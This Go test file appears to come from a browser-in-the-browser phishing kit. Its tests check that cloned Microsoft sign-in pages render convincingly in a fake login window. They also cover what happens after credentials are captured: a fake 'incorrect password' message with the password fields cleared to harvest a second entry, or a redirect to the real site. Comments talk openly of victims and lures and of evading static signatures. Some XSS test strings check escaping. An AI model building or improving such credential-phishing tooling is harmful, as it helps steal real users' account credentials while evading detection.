package webweapon

// A cloned login page as the landing.
//
// A clone is a COMPLETE HTML DOCUMENT, and the landing is inlined as
// `<div id="bitb-landing">{{landing}}</div>`. The HTML parser discards an
// <html>, <head> and <body> that appear inside a div, so everything that makes
// a real login page look like itself — which on every major IdP lives in the
// head — was thrown away. The content survived in the DOM, unstyled, and the
// page rendered as the landing div's own #eef0f3 background. Measured in the
// designer preview before this: 18 268 bytes of srcdoc containing the cloned
// form, rendering blank.
//
// These tests pin the wrapper, the escaping, and the ONE place the bridge
// between the two documents is allowed to exist.

import (
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

const cloneDoc = `<!doctype html><html><head><title>Sign in</title>` +
	`<style>body{background:#fff;font:14px "Segoe UI"}</style></head>` +
	`<body><form><input type="email" name="loginfmt"/>` +
	`<input type="submit" id="idSIButton9" value="Next"/></form></body></html>`

// A whole document gets its own document. A fragment does not — the raw-HTML
// escape hatch is also used for snippets, and wrapping a snippet would break
// the one thing it is for.
func TestWholeDocumentLandingGetsItsOwnFrameAndAFragmentDoesNot(t *testing.T) {
	for _, tc := range []struct {
		name    string
		landing string
		wrapped bool
	}{
		{"a cloned document", cloneDoc, true},
		{"doctype only", "<!DOCTYPE html>\n<html><body>x</body></html>", true},
		{"no doctype but an html tag", "<html><body>x</body></html>", true},
		{"a fragment", `<div>own<button data-bitb-open>go</button></div>`, false},
		{"a styled fragment", `<style>.a{color:red}</style><p>text</p>`, false},
	} {
		got := landingBody(tc.landing, false)
		isWrapped := strings.Contains(got, `<iframe id="bitb-clone"`)
		if isWrapped != tc.wrapped {
			t.Errorf("%s: wrapped=%v, want %v\n%s", tc.name, isWrapped, tc.wrapped,
				trunc(got, 160))
		}
		if !tc.wrapped && got != tc.landing {
			t.Errorf("%s: a fragment was modified:\n%q", tc.name, got)
		}
	}
}

// The clone's HEAD is what the whole fix is about. If it does not reach the
// frame, the page is still unstyled and the wrapper bought nothing.
func TestTheClonesHeadSurvivesIntoTheFrame(t *testing.T) {
	b, err := BITB(bitbOpts(BITBOptions{Landing: cloneDoc}))
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	for _, want := range []string{
		"&lt;head&gt;",                  // the head tag, escaped into the attribute
		"Segoe UI",                      // the clone's own font declaration
		"&lt;style&gt;",                 // and its stylesheet
		`<iframe id="bitb-clone"`,       // in its own document
		"#bitb-clone{position:absolute", // sized to fill the landing area
	} {
		if !strings.Contains(s, want) {
			t.Errorf("the built page does not contain %q", want)
		}
	}
	// And the clone must NOT appear unescaped in the body, which is the bug.
	if strings.Contains(s, "<input type=\"email\" name=\"loginfmt\"/>") {
		t.Error("the clone was inlined as live markup as well as into the frame — " +
			"it would render twice, once of them unstyled")
	}
}

// A cloned page contains quotes. An unescaped one ends the srcdoc attribute and
// spills the rest of the document into the lure page's markup as live HTML.
func TestTheSrcdocAttributeIsEscaped(t *testing.T) {
	evil := `<!doctype html><html><body>` +
		`<div class="x" onmouseover="alert(1)">` +
		`" onload="alert(2)" x="` +
		`</body></html>`
	got := landingBody(evil, false)

	// Everything after the opening quote up to the closing one is the value.
	i := strings.Index(got, `srcdoc="`)
	if i < 0 {
		t.Fatalf("no srcdoc attribute:\n%s", got)
	}
	val := got[i+len(`srcdoc="`):]
	j := strings.Index(val, `"`)
	if j < 0 {
		t.Fatalf("the srcdoc attribute is never closed:\n%s", got)
	}
	// The attribute must end at the iframe's own closing quote, i.e. what
	// follows is the tag's end — not more of the document.
	rest := strings.TrimSpace(val[j+1:])
	if rest != "></iframe>" {
		t.Errorf("the document escaped its attribute; what follows the value is %q", trunc(rest, 120))
	}
	if strings.Contains(got, `onload="alert(2)"`) {
		t.Error("an attribute from the clone became an attribute of the iframe")
	}
}

// The documented contract is window.bitbOpen(), which the designer's own
// placeholder tells the operator to call. Inside its own frame that resolves to
// the FRAME's window, so the contract has to be bridged rather than changed —
// or every clone already written against it breaks with a click that does
// nothing.
func TestTheOpenContractIsBridgedIntoTheFrame(t *testing.T) {
	got := landingBody(cloneDoc, false)
	if !strings.Contains(got, "window.bitbOpen=function") {
		t.Errorf("no bridge for window.bitbOpen() inside the frame:\n%s", trunc(got, 200))
	}
	// Inside the document, not hoisted out of it.
	if strings.Index(got, "window.bitbOpen=function") > strings.Index(got, "&lt;/body&gt;") {
		t.Error("the bridge was appended after </body> instead of inside the document")
	}
}

// postMessage is the preview's route and ONLY the preview's.
//
// TestDesignerBridgeIsAbsentFromLiveBuilds states the reason: a delivered page
// that can postMessage to whatever framed it is a channel out of the page
// nobody asked for. The first version of the clone bridge added the listener
// unconditionally and that test caught it — this one keeps the narrower
// invariant that the CLONE case does not reopen the hole either.
func TestThePostMessageBridgeExistsOnlyInThePreview(t *testing.T) {
	live, err := BITB(bitbOpts(BITBOptions{Landing: cloneDoc}))
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(live), "postMessage") {
		t.Error("a DELIVERED build with a cloned landing contains postMessage")
	}
	// The direct call is all a real build needs: the frame is same-origin with
	// the lure page, so this is not the designer bridge but the feature itself.
	if !strings.Contains(string(live), "parent.bitbOpen") {
		t.Error("a delivered build has no route from the clone frame to the open function")
	}
	// And none of the designer's own machinery leaks in with it.
	for _, bad := range []string{"data-lp", "nwse-resize", "lp-sel"} {
		if strings.Contains(string(live), bad) {
			t.Errorf("a delivered build with a clone contains the designer artefact %q", bad)
		}
	}

	prev, err := BITB(bitbOpts(BITBOptions{Landing: cloneDoc, Preview: true}))
	if err != nil {
		t.Fatal(err)
	}
	s := string(prev)
	if !strings.Contains(s, "rd-bitb-open") {
		t.Error("the preview has no postMessage fallback — its sandbox blocks parent access, " +
			"so the open button in a cloned page would do nothing")
	}
	if !strings.Contains(s, "window.addEventListener('message'") {
		t.Error("the preview sends the message but nothing listens for it")
	}
}

// A fragment landing must not grow a listener either: the gate is the clone,
// not the preview alone.
func TestAFragmentLandingAddsNoBridgeEvenInThePreview(t *testing.T) {
	prev, err := BITB(bitbOpts(BITBOptions{Landing: "<div>own</div>", Preview: true}))
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(prev), "rd-bitb-open") {
		t.Error("a fragment landing added the clone bridge, which it has no use for")
	}
}

func trunc(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}

// ── what happens after the harvest ──────────────────────────────────────────
//
// THE BEHAVIOUR IS EXECUTED HERE, not pattern-matched. The old handoff called
// `window.bitbOpen()` after capturing — it re-opened the window the victim was
// already looking at, which is the one moment the whole composition has to
// hold. Replacing that with a dropdown is only worth anything if each choice
// actually does what its label says, and a message that is inserted into the
// wrong node or a redirect that targets the frame instead of the top document
// looks identical to a working one from the outside.

// pcHarness is a DOM stub with exactly the surface the post-capture script
// touches. Anything it does not implement throws, which is its own assertion.
const pcHarness = `
var inserted=[], navigated=[], cleared=0;
function mkInput(type){ return {type:type, value:'secret', setAttribute:function(){}}; }
var pwds=[mkInput('password'), mkInput('password')];
var formFirst={tag:'first'};
var form={
  firstChild: formFirst,
  insertBefore:function(node,ref){ inserted.push({node:node, before:ref===formFirst}); }
};
globalThis.window=globalThis;
globalThis.parent=globalThis;
globalThis.document={
  getElementById:function(){ return null; },
  createElement:function(){ return {id:'', textContent:'', setAttribute:function(k,v){this[k]=v;}}; },
  querySelector:function(sel){ return sel==='form' ? form : null; },
  querySelectorAll:function(sel){
    if(/password/.test(sel)){ return {forEach:function(f){ pwds.forEach(function(p){ cleared++; f(p); }); }}; }
    return {forEach:function(){}};
  }
};
globalThis.top={location:{replace:function(u){ navigated.push({where:'top', url:u}); }}};
globalThis.location={replace:function(u){ navigated.push({where:'frame', url:u}); }};
`

// pcScript pulls the bridge script out of a generated window document.
func pcScript(t *testing.T, o BITBOptions) string {
	t.Helper()
	doc := windowDocument(cloneDoc, o, "https://login.microsoftonline.com/common/oauth2/v2.0/authorize")
	i := strings.Index(doc, "<script>")
	j := strings.Index(doc, "</script>")
	if i < 0 || j < 0 {
		t.Fatalf("no bridge script in the window document:\n%s", trunc(doc, 300))
	}
	return doc[i+len("<script>") : j]
}

// pcRun executes the bridge, calls window.bitbCaptured(), and reports what the
// stub DOM saw.
func pcRun(t *testing.T, o BITBOptions) struct {
	Message   string
	Inserted  bool
	BeforeTop bool
	Cleared   int
	NavWhere  string
	NavURL    string
} {
	t.Helper()
	node := nodeBin(t)
	script := pcHarness + pcScript(t, o) + `
window.bitbCaptured();
console.log(JSON.stringify({
  message:   inserted.length ? String(inserted[0].node.textContent) : '',
  inserted:  inserted.length > 0,
  beforeTop: inserted.length ? !!inserted[0].before : false,
  cleared:   cleared,
  navWhere:  navigated.length ? navigated[0].where : '',
  navURL:    navigated.length ? navigated[0].url : ''
}));
`
	f := filepath.Join(t.TempDir(), "pc.js")
	if err := os.WriteFile(f, []byte(script), 0o600); err != nil {
		t.Fatal(err)
	}
	out, err := exec.Command(node, f).CombinedOutput()
	if err != nil {
		t.Fatalf("node failed: %s\n--- script ---\n%s", out, script)
	}
	var r struct {
		Message   string
		Inserted  bool
		BeforeTop bool
		Cleared   int
		NavWhere  string
		NavURL    string
	}
	if err := json.Unmarshal([]byte(strings.TrimSpace(string(out))), &r); err != nil {
		t.Fatalf("harness output %q: %v", out, err)
	}
	return r
}

// "Wrong password" is the default BECAUSE it is the only one that produces a
// second attempt, and a first entry is as likely to be a typo as anything else.
// That means two things have to happen together: the message appears, and the
// password field is cleared so the retry is a fresh entry rather than the
// browser re-submitting the same value.
func TestWrongPasswordShowsAMessageAndClearsTheSecret(t *testing.T) {
	for _, o := range []BITBOptions{
		{WindowHTML: cloneDoc},                       // empty => the default
		{WindowHTML: cloneDoc, PostCapture: "error"}, // named
		{WindowHTML: cloneDoc, PostCapture: "ERROR"}, // and case-insensitively
	} {
		r := pcRun(t, o)
		if !r.Inserted {
			t.Errorf("%q inserted no message at all", o.PostCapture)
			continue
		}
		if !r.BeforeTop {
			t.Errorf("%q put the message somewhere other than the top of the form", o.PostCapture)
		}
		if !strings.Contains(r.Message, "incorrect") {
			t.Errorf("%q message = %q, want a wrong-password wording", o.PostCapture, r.Message)
		}
		if r.Cleared != 2 {
			t.Errorf("%q cleared %d password fields, want both — a retry that re-submits "+
				"the same value captures nothing new", o.PostCapture, r.Cleared)
		}
		if r.NavWhere != "" {
			t.Errorf("%q navigated (%s), which loses the chance of a retry", o.PostCapture, r.NavWhere)
		}
	}
}

// "Session expired" is the same mechanism with wording that fits a lure whose
// pretext already was "your session timed out".
func TestSessionExpiredUsesItsOwnWording(t *testing.T) {
	r := pcRun(t, BITBOptions{WindowHTML: cloneDoc, PostCapture: "expired"})
	if !strings.Contains(strings.ToLower(r.Message), "expired") {
		t.Errorf("message = %q, want the session-expired wording", r.Message)
	}
	if strings.Contains(r.Message, "incorrect") {
		t.Errorf("message = %q — it fell back to the wrong-password text", r.Message)
	}
}

// A redirect must send the TOP document. A navigation inside the frame would hit
// the same X-Frame-Options that made inlining the clone necessary in the first
// place, so the victim would see a blank window instead of the real sign-in.
func TestRedirectNavigatesTheTopDocumentAndNotTheFrame(t *testing.T) {
	r := pcRun(t, BITBOptions{WindowHTML: cloneDoc, PostCapture: "redirect"})
	if r.NavWhere != "top" {
		t.Errorf("navigated %q, want \"top\" — a frame navigation hits X-Frame-Options", r.NavWhere)
	}
	if !strings.Contains(r.NavURL, "login.microsoftonline.com") {
		t.Errorf("redirected to %q, want the target URL", r.NavURL)
	}
	if r.Inserted {
		t.Error("a redirect also inserted a message, which nobody would see")
	}
}

// The built-in strings are generic ON PURPOSE: a provider's exact error wording
// is both a trademark decision and a perfect static signature. The custom field
// is where an operator takes that decision.
func TestCustomTextOverridesTheGenericWording(t *testing.T) {
	const own = "Diese Anmeldung konnte nicht abgeschlossen werden."
	r := pcRun(t, BITBOptions{WindowHTML: cloneDoc, PostCapture: "custom", PostCaptureText: own})
	if r.Message != own {
		t.Errorf("message = %q, want the operator's own text", r.Message)
	}
	// And it applies to the other message kinds too, rather than only to
	// "custom" — an operator who types a replacement means it.
	r2 := pcRun(t, BITBOptions{WindowHTML: cloneDoc, PostCapture: "error", PostCaptureText: own})
	if r2.Message != own {
		t.Errorf("with PostCapture=error the custom text was ignored: %q", r2.Message)
	}
}

// Every kind the designer offers must be implemented, and nothing may be
// implemented that the designer does not offer. The dropdown is filled from
// PostCaptureKinds, so a kind missing from one side is a control that does
// nothing or a behaviour nobody can select.
func TestEveryOfferedPostCaptureKindDoesSomething(t *testing.T) {
	kinds := PostCaptureKinds()
	if len(kinds) < 4 {
		t.Fatalf("only %d post-capture kinds offered", len(kinds))
	}
	for _, k := range kinds {
		r := pcRun(t, BITBOptions{WindowHTML: cloneDoc, PostCapture: k.Key})
		if !r.Inserted && r.NavWhere == "" {
			t.Errorf("the offered kind %q does nothing at all", k.Key)
		}
		if strings.TrimSpace(k.Note) == "" {
			t.Errorf("the kind %q has no note explaining why it exists", k.Key)
		}
	}
}

// ── the wallpaper goes behind the window ────────────────────────────────────
//
// A branded IdP page is a full-screen image with a ~440 px card centred on it.
// The first version of the handoff put the whole document in the window, so a
// 1920 px wallpaper was cropped into a 660 px frame while the lure page behind
// stayed an empty grey rectangle — both halves of the composition wasted, and
// the crop is the thing a victim notices first.

// brandedClone is the shape a cloned branded Entra page has: a wallpaper as an
// embedded data URI on one element, and a card.
func brandedClone(wallpaperBytes int) string {
	return `<!doctype html><html><head><title>Sign in</title>` +
		`<style>.sign-in-box{max-width:440px}</style></head><body>` +
		`<div id="lightboxBackgroundContainer">` +
		`<div id="backgroundImage" class="background-image" ` +
		`style="background-image: url(&quot;data:image/*;base64,` +
		strings.Repeat("A", wallpaperBytes) + `&quot;);"></div></div>` +
		`<div class="sign-in-box"><form><input type="email" name="loginfmt"/>` +
		`<input type="submit" id="idSIButton9" value="Next"/></form></div>` +
		`<div style="background-image:url(data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=)"></div>` +
		`</body></html>`
}

// The LONGEST url() is the wallpaper, and that heuristic is reading file size
// rather than guessing at a name: a login page's other backgrounds are icons
// and 1-px textures.
func TestTheSplitTakesTheLargestBackgroundAndLeavesTheIcons(t *testing.T) {
	sp := SplitClonedLogin(brandedClone(4000))

	if sp.Background == "" {
		t.Fatal("no wallpaper found in a branded clone")
	}
	if !strings.HasPrefix(sp.Background, "data:image/*;base64,AAAA") {
		t.Errorf("the wrong background was picked: %.60s…", sp.Background)
	}
	// The icon stays where it is.
	if !strings.Contains(sp.Window, "svg+xml") {
		t.Error("the small icon background was removed as well")
	}
	// And the wallpaper is gone from the window.
	if strings.Contains(sp.Window, "AAAA") {
		t.Error("the wallpaper is still in the window document")
	}
	// The card survives untouched.
	if !strings.Contains(sp.Window, `name="loginfmt"`) ||
		!strings.Contains(sp.Window, "sign-in-box") {
		t.Errorf("the split damaged the card:\n%s", trunc(sp.Window, 300))
	}
	// The carrier element is still there, just without the rule — removing the
	// element could break a layout that positions siblings against it.
	if !strings.Contains(sp.Window, `id="backgroundImage"`) {
		t.Error("the split removed the carrier element rather than its declaration")
	}
}

// An unbranded page has nothing to move, and must come back untouched rather
// than subtly rewritten.
func TestAnUnbrandedCloneIsReturnedByteIdentical(t *testing.T) {
	for _, doc := range []string{
		cloneDoc,
		`<html><body><div style="background-image:url(data:image/gif;base64,R0lGODlhAQABAAAAACw=)"></div></body></html>`,
		`<html><body><div style="background-image:url(https://cdn.example.com/bg.png)"></div></body></html>`,
	} {
		sp := SplitClonedLogin(doc)
		if sp.Background != "" {
			t.Errorf("a wallpaper was invented from %.60s… → %.40s…", doc, sp.Background)
		}
		if sp.Window != doc {
			t.Errorf("the document was modified with nothing to move:\n%s", trunc(sp.Window, 200))
		}
	}
}

// End to end through the builder: the window loses the wallpaper and the lure
// page gains it.
func TestTheBuilderPutsTheWallpaperBehindTheWindow(t *testing.T) {
	b, err := BITB(bitbOpts(BITBOptions{WindowHTML: brandedClone(4000)}))
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)

	// Exactly once: behind the window, not in it as well.
	if n := strings.Count(s, "base64,AAAA"); n != 1 {
		t.Fatalf("the wallpaper appears %d times, want exactly 1 (behind the window)", n)
	}
	// And it is the PAGE's background, i.e. inside the .lp-root rule.
	i := strings.Index(s, ".lp-root{background-image")
	if i < 0 {
		t.Errorf("the wallpaper is present but not as the lure page's background:\n%s",
			trunc(s[strings.Index(s, "base64,AAAA")-200:], 240))
	}
	for _, want := range []string{"background-size:cover", "background-position:center"} {
		if !strings.Contains(s, want) {
			t.Errorf("the page background has no %q, so a 1920px image would tile or stretch", want)
		}
	}
	// The card is in the window.
	if !strings.Contains(s, `id="pop-frame" srcdoc=`) {
		t.Error("the card did not end up in the window frame")
	}
}

// The operator can keep the wallpaper inside the window, which is the right
// choice for a MAXIMISED window where the frame is the screen.
func TestNoCloneBackdropKeepsTheWallpaperInTheWindow(t *testing.T) {
	b, err := BITB(bitbOpts(BITBOptions{WindowHTML: brandedClone(4000), NoCloneBackdrop: true}))
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	if strings.Contains(s, ".lp-root{background-image") {
		t.Error("the wallpaper was moved behind the window despite NoCloneBackdrop")
	}
	if n := strings.Count(s, "base64,AAAA"); n != 1 {
		t.Errorf("the wallpaper appears %d times, want 1 (inside the window)", n)
	}
}

// An operator's explicit page background is not overwritten by a clone's.
func TestAnExplicitPageBackgroundWins(t *testing.T) {
	page := LurePresetPage("doc-portal", LocaleFor("en"))
	page.Background = "data:image/gif;base64,MINE"
	b, err := BITB(bitbOpts(BITBOptions{WindowHTML: brandedClone(4000), Page: &page}))
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	if !strings.Contains(s, "base64,MINE") {
		t.Error("the operator's own page background was replaced by the clone's")
	}
	// The clone's wallpaper is still taken OUT of the window — leaving it there
	// would crop it in the frame, which is the fault being fixed.
	if strings.Contains(s, "base64,AAAA") {
		t.Error("the clone's wallpaper stayed in the window")
	}
}

// A url() value lands inside a CSS string in a <style> block. A quote in it
// would end the declaration and everything after it becomes markup.
func TestThePageBackgroundValueCannotBreakOutOfTheStylesheet(t *testing.T) {
	page := LurePresetPage("blank", LocaleFor("en"))
	page.Background = `x");}</style><script>alert(1)</script><style>a{`
	html, err := RenderLure(page, false)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(html, "<script>alert(1)") {
		t.Errorf("a background value escaped the stylesheet:\n%s", trunc(html, 400))
	}
	if strings.Contains(html, "</style><style") {
		t.Error("the background value closed the style block")
	}
}
